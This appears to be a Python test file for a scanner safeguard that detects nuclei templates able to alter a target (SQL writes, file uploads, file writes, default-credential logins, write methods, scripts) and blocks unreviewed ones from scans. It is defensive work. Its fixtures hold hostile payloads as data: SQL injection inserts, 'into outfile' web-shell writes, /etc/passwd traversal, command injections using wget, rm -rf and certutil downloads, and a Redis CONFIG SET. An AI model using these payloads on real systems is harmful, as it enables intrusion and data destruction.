"""Шаблоны nuclei, которые меняют состояние цели (nucleisafe): признаки на синтетических шаблонах, разбор
(nuclei_review.json) и блокировка неразобранных шаблонов в аргументах всех прогонов. Сеть не нужна."""

import re
from pathlib import Path

from kaskan_scanner import nucleisafe, tools

INFO = """id: {tid}

info:
  name: Synthetic {tid}
  author: test
  severity: high
  description: |
    The flaw lets an attacker INSERT INTO users and upload files (text of the description is not a request).
  tags: {tags}
"""


def tpl(tid: str, body: str, tags: str = "cve,vuln") -> str:
    return INFO.format(tid=tid, tags=tags) + body


GET_PLAIN = """
http:
  - method: GET
    path:
      - "{{BaseURL}}/api/version?q=1"
    matchers:
      - type: word
        words:
          - "DELETE FROM sessions"
          - "INSERT INTO users"
"""


def raw(request: str, extra: str = "") -> str:
    lines = "\n".join("        " + line for line in request.strip("\n").split("\n"))
    return f"\nhttp:\n  - raw:\n      - |\n{lines}\n{extra}"


EXTRACTOR = """    extractors:
    - type: regex
      regex:
        - 'UPDATE users SET admin=1'
"""
STACKED_INSERT = "POST /ajax.php HTTP/1.1\nHost: {{Hostname}}\n\nq=1');INSERT INTO tag VALUES (1);--"
COMMENTED_INSERT = "POST /ajax.php HTTP/1.1\nHost: {{Hostname}}\n\nid=1;insert/**/into/**/t values(1)"


def sig(text: str) -> set[str]:
    return set(nucleisafe.signals(text))


def test_request_text_drops_info_matchers_and_extractors():
    text = tpl("a", GET_PLAIN + EXTRACTOR)
    req = nucleisafe.request_text(text)
    assert "{{BaseURL}}/api/version" in req
    for gone in ("INSERT INTO", "DELETE FROM", "UPDATE users", "description", "Synthetic"):
        assert gone not in req
    # SQL только в описании и матчерах (и в последовательности на том же отступе) - не признак
    assert sig(text) == set()


def test_plain_get_has_no_signals():
    assert sig(tpl("g", GET_PLAIN)) == set()
    assert sig(tpl("g2", raw("GET /index.php?page=../../etc/passwd HTTP/1.1\nHost: {{Hostname}}"))) == set()


def test_post_and_write_methods():
    assert sig(tpl("p", raw("POST /search HTTP/1.1\nHost: {{Hostname}}\n\nq=test"))) == {"post"}
    assert "write-method" in sig(tpl("d", raw("DELETE /api/items/1 HTTP/1.1\nHost: {{Hostname}}")))
    assert "write-method" in sig(tpl("m", "\nhttp:\n  - method: PATCH\n    path:\n      - \"{{BaseURL}}/x\"\n"))


def test_sql_write_plain_encoded_and_commented():
    assert "sql-write" in sig(tpl("s1", raw(STACKED_INSERT)))
    assert "sql-write" in sig(tpl("s2", raw("GET /x.php?id=1%3Binsert%20into%20t%20values(1) HTTP/1.1")))
    assert "sql-write" in sig(tpl("s3", raw(COMMENTED_INSERT)))
    assert "sql-write" in sig(tpl("s4", raw("GET /x.php?id=1+union+select+1+into+outfile+'/var/www/a.php' HTTP/1.1")))
    # чтение (union select, sleep) - не запись
    assert "sql-write" not in sig(tpl("s5", raw("GET /x.php?id=1+union+select+version(),sleep(5) HTTP/1.1")))


def test_upload_and_file_write():
    multipart = ("POST /upload HTTP/1.1\nContent-Type: multipart/form-data; boundary=b\n\n--b\n"
                 'Content-Disposition: form-data; name="file"; filename="a.php"\n\n<?php echo 1; ?>\n--b--')
    assert "upload" in sig(tpl("u", raw(multipart)))
    assert "file-write" in sig(tpl("f1", raw("GET /cgi-bin/x?cmd=id>/www/{{randstr}}.txt HTTP/1.1")))
    assert "file-write" in sig(tpl("f2", raw("GET /x?c=%60echo%20abc%20%3E%20..%2Fa.txt%60 HTTP/1.1")))
    assert "file-write" in sig(tpl("f3", raw("GET /x?c=$(wget+http://{{interactsh-url}}) HTTP/1.1")))
    assert "file-write" not in sig(tpl("f4", raw("GET /x?c=$(id) HTTP/1.1")))


def test_credentials():
    basic = raw("GET /admin HTTP/1.1\nAuthorization: Basic YWRtaW46YWRtaW4=")
    assert "credentials" in sig(tpl("c1", basic))
    assert "credentials" in sig(tpl("c2", raw("POST /login HTTP/1.1\n\nusername=admin&password=admin")))
    variables = '\nvariables:\n  username: "admin"\n  password: "secret"\n'
    assert "credentials" in sig(tpl("c3", variables + raw("POST /login HTTP/1.1\n\nu={{username}}&p={{password}}")))
    payloads = '\nhttp:\n  - method: POST\n    path:\n      - "{{BaseURL}}/login"\n    payloads:\n      users:\n' \
               '        - admin\n      passwords:\n        - admin\n'
    assert "credentials" in sig(tpl("c4", payloads))
    # случайный пароль - заведомо неудачный вход, не признак учетных данных
    assert "credentials" not in sig(tpl("c5", raw("POST /login HTTP/1.1\n\nuser={{randstr}}&password={{randstr}}")))
    assert "credentials" not in sig(tpl("c6", raw("POST /login HTTP/1.1\n\nuser=x&password=")))


def test_api_writes_get_actions_and_external_hosts():
    gql = raw('POST /graphql HTTP/1.1\nContent-Type: application/json\n\n{"query":"mutation { addUser(n: 1) }"}')
    assert "graphql-mutation" in sig(tpl("q1", gql))
    rpc = raw('POST /rpc HTTP/1.1\n\n{"jsonrpc":"2.0","method":"settings.setValue","params":[]}')
    assert "rpc-write" in sig(tpl("q2", rpc))
    listing = raw("POST /xmlrpc.php HTTP/1.1\n\n<methodCall><methodName>system.listMethods</methodName></methodCall>")
    assert sig(tpl("q3", listing)) == {"post"}
    assert sig(tpl("ga", raw("GET /api/system/reboot HTTP/1.1"))) == {"get-action"}
    assert sig(tpl("gb", raw("GET /user/save?name={{randstr}} HTTP/1.1"))) == {"get-action"}
    # слова внутри других слов и регистр: savename, nodelete - не действия
    assert sig(tpl("gc", raw("GET /files/download?savename=a&nodeleted=1 HTTP/1.1"))) == set()
    assert sig(tpl("gd", raw("GET /api/setConfig?a=1 HTTP/1.1"))) == {"get-action"}
    ext = "\nhttp:\n  - method: GET\n    path:\n      - \"https://api.example.invalid/v1/check\"\n"
    assert sig(tpl("e1", ext)) == {"external-host"}
    assert "external-host" in sig(tpl("e2", raw("POST https://login.example.invalid/auth HTTP/1.1\n\na=1")))


def _get(path: str) -> str:
    return '\nhttp:\n  - method: GET\n    path:\n      - "{{BaseURL}}' + path + '"\n'


def test_review_gaps_in_methods_raw_and_paths():
    """Формы, которые детектор раньше пропускал (ревью сканера): raw одной строкой в кавычках, метод из
    переменной, подмена метода заголовком и _method, path списком в строку."""
    inline = '\nhttp:\n  - raw:\n      - "POST /api/items HTTP/1.1\\r\\nHost: {{Hostname}}\\r\\n\\r\\nname=1"\n'
    assert sig(tpl("a", inline)) == {"post"}
    inline_put = "\nhttp:\n  - raw:\n      - 'PUT /api/items/1 HTTP/1.1\\nHost: {{Hostname}}'\n"
    assert "write-method" in sig(tpl("a", inline_put))
    second = ('\nhttp:\n  - raw:\n      - "GET / HTTP/1.1\\r\\nHost: x\\r\\n\\r\\n'
              'DELETE /api/u/1 HTTP/1.1\\r\\nHost: x"\n')
    assert "write-method" in sig(tpl("a", second))  # второй запрос в той же строке (pipelining)
    var = '\nhttp:\n  - method: "{{method}}"\n    path:\n      - "{{BaseURL}}/api/items"\n'
    assert nucleisafe.signals(tpl("a", var))["write-method"] == "{{VAR}}"
    assert "write-method" in sig(tpl("a", raw("{{verb}} /api/items HTTP/1.1\nHost: {{Hostname}}")))
    override = raw("GET /api/items/1 HTTP/1.1\nHost: {{Hostname}}\nX-HTTP-Method-Override: DELETE")
    assert nucleisafe.signals(tpl("a", override))["write-method"] == "DELETE"
    assert "write-method" in sig(tpl("a", raw("GET /x HTTP/1.1\nX-Method-Override: PATCH")))
    assert "write-method" in sig(tpl("a", _get("/api/items/1?_method=DELETE")))
    assert "write-method" in sig(tpl("a", raw('POST /x HTTP/1.1\n\n{"_method": "PUT"}')))
    assert sig(tpl("a", raw("GET /x HTTP/1.1\nX-HTTP-Method-Override: GET"))) == set()
    listed = '\nhttp:\n  - method: GET\n    path: ["{{BaseURL}}/ok", "{{BaseURL}}/admin/delete?id=1"]\n'
    assert nucleisafe.signals(tpl("a", listed))["get-action"] == "/admin/delete?id=1"
    foreign = '\nhttp:\n  - method: GET\n    path: ["{{BaseURL}}/ok", "https://api.example.invalid/x"]\n'
    assert nucleisafe.signals(tpl("a", foreign))["external-host"] == "https://api.example.invalid/x"
    assert nucleisafe.foreign_target(tpl("a", foreign)) == "https://api.example.invalid/x"
    assert sig(tpl("a", '\nhttp:\n  - method: GET\n    path: ["{{BaseURL}}/a", "{{BaseURL}}/b?q=1"]\n')) == set()


def test_file_write_verbs():
    """Глаголы записи и удаления файлов, которых не было в FILE_WRITE (каждая форма отдельно)."""
    cases = ["; rm /tmp/f", ";rm -rf /var/www/x", "& del C:\\inetpub\\x.txt", "| erase c:/x.txt",
             "Remove-Item C:/x.txt", "<?php @unlink(__FILE__); ?>", "curl http://{{interactsh-url}} -o /tmp/x",
             "curl --output /tmp/x http://a", "certutil -urlcache -split -f http://{{interactsh-url}}/a a.exe",
             "sed -i s/a/b/ /etc/x", "dd if=/dev/zero of=/tmp/x", "fs.appendFileSync('/tmp/x', d)",
             "require('fs').appendFile('/tmp/x', d)", "fs.createWriteStream('/tmp/x')",
             "System.IO.File.WriteAllBytes('c:/x', b)", "File.write('/tmp/x', 'a')"]
    for cmd in cases:
        body = raw("GET /cgi?c=" + cmd + " HTTP/1.1\nHost: {{Hostname}}")
        assert "file-write" in sig(tpl("a", body)), cmd
    # чтение и вывод без записи - не признак
    for cmd in ["cat /etc/passwd", "curl http://{{interactsh-url}}", "type c:/windows/win.ini", "id", "whoami",
                "certutil -hashfile x", "sed s/a/b/ /etc/hosts", "model=delete-me"]:
        body = raw("GET /cgi?c=" + cmd + " HTTP/1.1\nHost: {{Hostname}}")
        assert "file-write" not in sig(tpl("a", body)), cmd


def test_network_templates():
    def net(data: str, kind: str = "") -> str:
        extra = f"\n        type: {kind}" if kind else ""
        return (f'\ntcp:\n  - inputs:\n      - data: "{data}"{extra}\n'
                '    host:\n      - "{{Hostname}}"\n    port: 6379\n')
    assert sig(tpl("n0", net("\\r\\n"))) == set()
    assert sig(tpl("n1", net("info\\r\\nquit\\r\\n"))) == {"net-send"}
    assert {"net-send", "net-write"} <= sig(tpl("n2", net("CONFIG SET dir /tmp\\r\\n")))
    sql = b"insert into t values(1)".hex()
    assert "sql-write" in sig(tpl("n3", net(sql, "hex")))


def test_digest_follows_requests_only():
    base = tpl("h", GET_PLAIN)
    same = base.replace("severity: high", "severity: low").replace("DELETE FROM sessions", "other")
    changed = base.replace("/api/version", "/api/delete")
    assert nucleisafe.request_digest(base) == nucleisafe.request_digest(same)
    assert nucleisafe.request_digest(base) != nucleisafe.request_digest(changed)
    assert re.fullmatch(r"[0-9a-f]{12}", nucleisafe.request_digest(base))


def test_unreviewed_uses_exclusions_and_digests():
    review = {"excluded": {"bad": ["write", "r"]}, "safe": {"ok": ["read", "aaaaaaaaaaaa", "r"]}}
    found = {"bad": ("p", "111111111111", {"post": "POST"}), "ok": ("p", "aaaaaaaaaaaa", {"post": "POST"}),
             "changed": ("p", "bbbbbbbbbbbb", {"post": "POST"})}
    found["ok2"] = ("p", "cccccccccccc", {"post": "POST"})
    review["safe"]["ok2"] = ["read", "dddddddddddd", "r"]
    assert sorted(nucleisafe.unreviewed(found, review)) == ["changed", "ok2"]


def test_review_file_is_consistent():
    review = nucleisafe.load_review()
    excluded, safe = review["excluded"], review["safe"]
    assert not set(excluded) & set(safe)
    x_cats = {"write", "file", "login", "account", "config", "send", "job", "external", "crash"}
    s_cats = {"read", "inject-read", "xss", "rce-read", "login-fail", "login-empty", "parse"}
    assert all(v[0] in x_cats and v[1] for v in excluded.values())
    assert all(v[0] in s_cats and re.fullmatch(r"[0-9a-f]{12}", v[1]) and v[2] for v in safe.values())
    # найденные при разборе 08.12: запись в базу, сброс пароля, смена настроек, вход паролем бэкдора
    for tid in ("chamilo-lms-sqli", "CVE-2021-29203", "CVE-2024-51483", "CVE-2026-42167", "backdoored-zte",
                "CVE-2015-3306", "CVE-2021-44521", "CVE-2020-36333"):
        assert tid in excluded and tid in tools.NUCLEI_EXCLUDED_IDS
    # вход без пароля стандартной учетной записью в открытую СУБД - находка, а не вход по паролю (решение 09.12)
    for tid in ("clickhouse-unauth", "unauth-psql", "tidb-unauth"):
        assert safe[tid][0] == "login-empty" and tid not in tools.NUCLEI_EXCLUDED_IDS


def _write(root: Path, rel: str, text: str) -> None:
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)


def test_unreviewed_templates_are_blocked_in_every_run(tmp_path):
    post = raw("POST /api/items HTTP/1.1\nHost: {{Hostname}}\n\nname={{randstr}}")
    _write(tmp_path, "http/cves/new-post.yaml", tpl("new-post", post))
    _write(tmp_path, "http/cves/plain.yaml", tpl("plain-get", GET_PLAIN))
    _write(tmp_path, "http/cves/tagged.yaml", tpl("tagged-post", post, tags="cve,intrusive"))
    _write(tmp_path, "http/default-logins/dl.yaml", tpl("in-excluded-dir", post))
    _write(tmp_path, "http/cves/info.yaml", tpl("info-post", post).replace("severity: high", "severity: info"))
    _write(tmp_path, "http/technologies/detect.yaml", tpl("tech-post", post).replace("severity: high",
                                                                                      "severity: info"))
    _write(tmp_path, "network/x.yaml", tpl("net-new", '\ntcp:\n  - inputs:\n      - data: "SET a 1\\r\\n"\n'))
    _write(tmp_path, "dast/fuzz.yaml", tpl("dast-new", post, tags="dast,fuzz"))
    blocked = tools.nuclei_blocked_ids(tmp_path)
    # не запустились бы и так: тег intrusive, исключенный каталог, info вне наборов panels/expose/tech
    assert blocked == ["dast-new", "net-new", "new-post", "tech-post"]
    for args in (tools.nuclei_args(tmp_path / "t", tmp_path / "o", "http", None, tmp_path),
                 tools.nuclei_args(tmp_path / "t", tmp_path / "o", "network", None, tmp_path),
                 tools.nuclei_panels_args(tmp_path / "t", tmp_path / "o", None, tmp_path),
                 tools.nuclei_tech_args(tmp_path / "t", tmp_path / "o", None, tmp_path, wordpress=False),
                 tools.nuclei_expose_args(tmp_path / "t", tmp_path / "o", None, tmp_path),
                 tools.nuclei_dast_args(tmp_path / "t", tmp_path / "o", None, tmp_path, "http://192.0.2.10:80")):
        assert args.count("-eid") == 1
        eid = set(args[args.index("-eid") + 1].split(","))
        assert set(blocked) <= eid and "chamilo-lms-sqli" in eid and "plain-get" not in eid
    expose = tools.nuclei_expose_args(tmp_path / "t", tmp_path / "o", None, tmp_path)
    assert "keycloak-openid-config" in expose[expose.index("-eid") + 1].split(",")


JS_NET = """
javascript:
  - code: |
      const net = require('nuclei/net');
      const s = net.Open('tcp', Host + ":" + Port);
      s.SendHex("aced0005");
"""


def test_script_protocol_is_a_signal_even_next_to_plain_http():
    """Код javascript/code делает с целью что угодно (свой TCP, десериализация, тело на 23 МБ): разбирается каждый.
    -pt http такие шаблоны не отсекает, если в них есть и http (CVE-2025-53770: flow с javascript и http)."""
    assert nucleisafe.signals(tpl("js", JS_NET))["script"] == "javascript: require('nuclei/net')"
    assert "script" in sig(tpl("mixed", GET_PLAIN + JS_NET))
    assert nucleisafe.signals(tpl("py", "\ncode:\n  - engine:\n      - py\n    source: |\n      print(1)\n"))[
        "script"] == "code"
    assert "script" not in sig(tpl("a", GET_PLAIN))


def test_duplicate_id_is_unreviewed(tmp_path):
    """Два файла с признаками и одним id: разбор привязан к одному отпечатку, а -eid снимает id целиком. Раньше
    nuclei_flagged брал последний файл, и файл с другими запросами шел под разбором первого."""
    post = raw("POST /api/search HTTP/1.1\nHost: {{Hostname}}\n\nq=1")
    _write(tmp_path, "http/cves/a.yaml", tpl("same-id", post))
    flagged = tools.nuclei_flagged(tmp_path)
    review = {"excluded": {}, "safe": {"same-id": ["read", flagged["same-id"][1], "поиск"]}}
    assert nucleisafe.unreviewed(flagged, review) == {}
    _write(tmp_path, "http/cves/b.yaml", tpl("same-id", raw("PUT /api/items/1 HTTP/1.1\nHost: {{Hostname}}\n\nx=1")))
    flagged = tools.nuclei_flagged(tmp_path)
    assert flagged["same-id"][1] == tools.DUPLICATE_DIGEST and "duplicate-id" in flagged["same-id"][2]
    assert list(nucleisafe.unreviewed(flagged, review)) == ["same-id"]
